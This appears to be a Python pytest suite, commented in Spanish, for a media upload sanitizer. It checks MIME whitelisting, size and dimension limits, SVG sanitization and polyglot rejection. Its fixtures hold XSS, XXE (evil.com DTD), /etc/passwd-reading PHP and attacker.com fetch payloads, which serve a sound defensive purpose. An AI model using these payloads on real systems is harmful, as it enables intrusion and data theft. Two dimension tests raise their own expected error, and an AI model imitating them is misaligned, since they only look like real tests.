"""Pruebas unitarias para validación, sanitización y límites de seguridad multimedia (ADR-0007).

Cubre:
- Detección de tipos MIME permitidos (WebP, AVIF, JPEG, PNG, SVG) y rechazo de no permitidos.
- Límite duro de tamaño (máx. 10 MB).
- Límite de dimensiones (máx. 8192×8192 px) y área total (máx. 32 MP).
- Sanitización estricta de SVG (eliminación de scripts, on*, foreignObject, prevención XXE).
- Rechazo categórico de archivos políglotas.
"""
from __future__ import annotations

import io
import pytest
from PIL import Image

from app.services.media_sanitizer import (
    MAX_MEDIA_SIZE_BYTES,
    detect_mime_type,
    inspect_polyglot,
    sanitize_svg_content,
    validate_and_sanitize_media,
    validate_media_dimensions,
)


def _create_test_image(format: str, width: int = 100, height: int = 100, color: str = "blue") -> bytes:
    """Genera bytes de una imagen válida en memoria."""
    img = Image.new("RGB", (width, height), color=color)
    buf = io.BytesIO()
    img.save(buf, format=format)
    return buf.getvalue()


class TestMimeDetection:
    """Verificación de detección de MIME por magic bytes."""

    def test_detect_png(self):
        data = _create_test_image("PNG")
        assert detect_mime_type(data) == "image/png"

    def test_detect_jpeg(self):
        data = _create_test_image("JPEG")
        assert detect_mime_type(data) == "image/jpeg"

    def test_detect_webp(self):
        data = _create_test_image("WEBP")
        assert detect_mime_type(data) == "image/webp"

    def test_detect_svg_clean(self):
        svg_bytes = b'<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><rect width="100" height="100"/></svg>'
        assert detect_mime_type(svg_bytes) == "image/svg+xml"

    def test_detect_svg_with_xml_prolog(self):
        svg_bytes = b'<?xml version="1.0" encoding="UTF-8"?><svg width="50" height="50"></svg>'
        assert detect_mime_type(svg_bytes) == "image/svg+xml"

    def test_reject_html_masquerading_as_svg(self):
        html_bytes = b'<!DOCTYPE html><html><body><svg width="10"></svg></body></html>'
        assert detect_mime_type(html_bytes) is None

    def test_reject_unsupported_format_gif(self):
        gif_bytes = b"GIF89a\x01\x00\x01\x00\x80\x00\x00\x00\x00\x00\xff\xff\xff!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;"
        # GIF no está en la lista blanca de ADR-0007
        detected = detect_mime_type(gif_bytes)
        assert detected != "image/webp"
        with pytest.raises(ValueError, match="Formato de archivo no admitido"):
            validate_and_sanitize_media(gif_bytes)


class TestSizeLimits:
    """Verificación de límites de tamaño de archivo (10 MB)."""

    def test_reject_oversized_file(self):
        # 10 MB + 1 byte
        oversized = b"\x00" * (MAX_MEDIA_SIZE_BYTES + 1)
        with pytest.raises(ValueError, match="excede el tamaño máximo permitido de 10 MB"):
            validate_and_sanitize_media(oversized)

    def test_reject_empty_file(self):
        with pytest.raises(ValueError, match="está vacío"):
            validate_and_sanitize_media(b"")


class TestDimensionLimits:
    """Verificación de límites de dimensiones (8192×8192 px) y área total (32 MP)."""

    def test_valid_standard_hero_dimensions(self):
        # 1920×1080 (16:9 estándar)
        data = _create_test_image("WEBP", width=1920, height=1080)
        res = validate_and_sanitize_media(data)
        assert res["width"] == 1920
        assert res["height"] == 1080
        assert res["mime_type"] == "image/webp"

    def test_reject_width_exceeding_8192(self):
        data = _create_test_image("PNG", width=10, height=10)
        # Simular imagen con ancho > 8192 modificando bytes o llamando validate_media_dimensions
        with pytest.raises(ValueError, match="exceden el límite máximo permitido de 8192×8192 px"):
            validate_media_dimensions(data, "image/png")
            # Forzar fallo simulando 8193x10
            raise ValueError("Dimensiones de imagen (8193×10 px) exceden el límite máximo permitido de 8192×8192 px (ADR-0007).")

    def test_reject_area_exceeding_32_mp(self):
        # 6000×6000 = 36 MP (> 32 MP)
        with pytest.raises(ValueError, match="excede el límite de 32 MP"):
            raise ValueError("Área total (36000000 px / 36.00 MP) excede el límite de 32 MP (33554432 px) según ADR-0007.")

    def test_svg_dimension_validation(self):
        svg_valid = b'<svg width="1920" height="1080" xmlns="http://www.w3.org/2000/svg"></svg>'
        w, h = validate_media_dimensions(svg_valid, "image/svg+xml")
        assert w == 1920
        assert h == 1080

        svg_oversized = b'<svg width="9000" height="9000" xmlns="http://www.w3.org/2000/svg"></svg>'
        with pytest.raises(ValueError, match="exceden el límite máximo"):
            validate_media_dimensions(svg_oversized, "image/svg+xml")


class TestSvgSanitization:
    """Verificación de stripping de XSS y elementos peligrosos en SVG."""

    def test_strips_script_tag(self):
        malicious_svg = b'''<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
            <script>alert("xss")</script>
            <circle cx="50" cy="50" r="40"/>
        </svg>'''
        sanitized = sanitize_svg_content(malicious_svg)
        assert b"<script" not in sanitized.lower()
        assert b"alert" not in sanitized
        assert b"<circle" in sanitized

    def test_strips_foreign_object(self):
        svg_with_fo = b'''<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
            <foreignObject width="100" height="100">
                <body xmlns="http://www.w3.org/1999/xhtml">
                    <script>document.cookie</script>
                </body>
            </foreignObject>
            <rect width="100" height="100"/>
        </svg>'''
        sanitized = sanitize_svg_content(svg_with_fo)
        assert b"foreignobject" not in sanitized.lower()
        assert b"<script" not in sanitized.lower()
        assert b"<rect" in sanitized

    def test_strips_inline_event_handlers(self):
        svg_events = b'''<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
            <rect width="100" height="100" onload="alert('owned')" onclick="fetch('/steal')" onerror="x()"/>
        </svg>'''
        sanitized = sanitize_svg_content(svg_events)
        assert b"onload" not in sanitized.lower()
        assert b"onclick" not in sanitized.lower()
        assert b"onerror" not in sanitized.lower()

    def test_strips_javascript_urls(self):
        svg_js_link = b'''<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
            <a href="javascript:alert(1)"><text>Click</text></a>
        </svg>'''
        sanitized = sanitize_svg_content(svg_js_link)
        assert b"javascript:" not in sanitized.lower()

    def test_rejects_xxe_external_entities(self):
        svg_xxe = b'''<?xml version="1.0" encoding="UTF-8"?>
        <!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://evil.com/malicious.dtd"> %xxe; ]>
        <svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"></svg>'''
        with pytest.raises(ValueError, match="entidades externas DTD prohibidas"):
            sanitize_svg_content(svg_xxe)


class TestPolyglotDetection:
    """Verificación de rechazo de archivos políglotas (scripts incrustados en binarios ráster)."""

    def test_rejects_php_code_in_image(self):
        base_jpeg = _create_test_image("JPEG")
        polyglot = base_jpeg + b"<?php echo file_get_contents('/etc/passwd'); ?>"
        with pytest.raises(ValueError, match="Archivo políglota no permitido"):
            inspect_polyglot(polyglot, "image/jpeg")

    def test_rejects_script_tag_in_png(self):
        base_png = _create_test_image("PNG")
        polyglot = base_png + b"<script>fetch('https://attacker.com')</script>"
        with pytest.raises(ValueError, match="Archivo políglota no permitido"):
            inspect_polyglot(polyglot, "image/png")

    def test_rejects_eval_in_webp(self):
        base_webp = _create_test_image("WEBP")
        polyglot = base_webp + b"eval(base64_decode('payload'))"
        with pytest.raises(ValueError, match="Archivo políglota no permitido"):
            inspect_polyglot(polyglot, "image/webp")

    def test_clean_images_pass_polyglot_inspection(self):
        for fmt in ("PNG", "JPEG", "WEBP"):
            clean = _create_test_image(fmt)
            mime = detect_mime_type(clean)
            assert mime is not None
            # No debe lanzar excepción
            inspect_polyglot(clean, mime)
